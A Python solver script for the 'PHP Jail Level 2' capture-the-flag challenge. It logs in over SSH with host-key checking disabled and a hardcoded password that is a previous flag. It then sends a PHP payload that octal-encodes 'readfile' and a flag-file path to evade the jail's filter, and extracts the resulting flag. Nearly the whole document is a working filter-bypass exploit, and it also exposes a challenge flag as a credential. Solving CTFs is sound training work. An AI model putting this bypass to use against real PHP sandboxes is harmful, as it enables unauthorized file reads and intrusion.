#!/usr/bin/env python3
import os
import pty
import re
import secrets
import select
import sys
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10224
USER = "level2"
PASSWORD = "FLAG-sW66QEY4y6724723c7w1i0oMt179E75y"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def read_until(fd, needles, timeout=20):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(fd, 8192)
        if not chunk:
            break
        buf += chunk
        text = buf.decode("utf-8", "replace")
        if any(n in text for n in needles):
            return text
    return buf.decode("utf-8", "replace")


def send(fd, line):
    os.write(fd, (line + "\r").encode())


def octal_for_shell_php(s):
    return "".join(f"\\\\{ord(ch):03o}" for ch in s)


FUNC = "readfile"
PATH = "/home/level2/flag.txt"
PAYLOAD = f'$f="{octal_for_shell_php(FUNC)}";$f("{octal_for_shell_php(PATH)}");'


def main():
    nonce = "VERIFY-phpjail2-" + secrets.token_hex(8)
    cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password", "-p", str(PORT), f"{USER}@{HOST}",
    ]
    pid, master = pty.fork()
    if pid == 0:
        os.execvp(cmd[0], cmd)
    try:
        text = read_until(master, ["password:", "yes/no"], 20)
        if "yes/no" in text:
            send(master, "yes")
            text += read_until(master, ["password:"], 10)
        if "password:" not in text:
            print(text)
            return 2
        send(master, PASSWORD)
        banner = read_until(master, ["Your input:"], 20)
        send(master, PAYLOAD)
        output = read_until(master, ["Your input:"], 20)
        send(master, "exit")
    finally:
        try:
            os.kill(pid, 15)
        except ProcessLookupError:
            pass
    print(f"NONCE={nonce}")
    print(f"PAYLOAD={PAYLOAD}")
    print("BANNER_SEEN=", "PHP Jail Level 2" in banner)
    print("OUTPUT_BEGIN")
    print(output)
    print("OUTPUT_END")
    match = FLAG_RE.search(output)
    if not match:
        return 1
    print(f"FLAG={match.group(0)}")
    print(f"REPRODUCED_NONCE={nonce}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
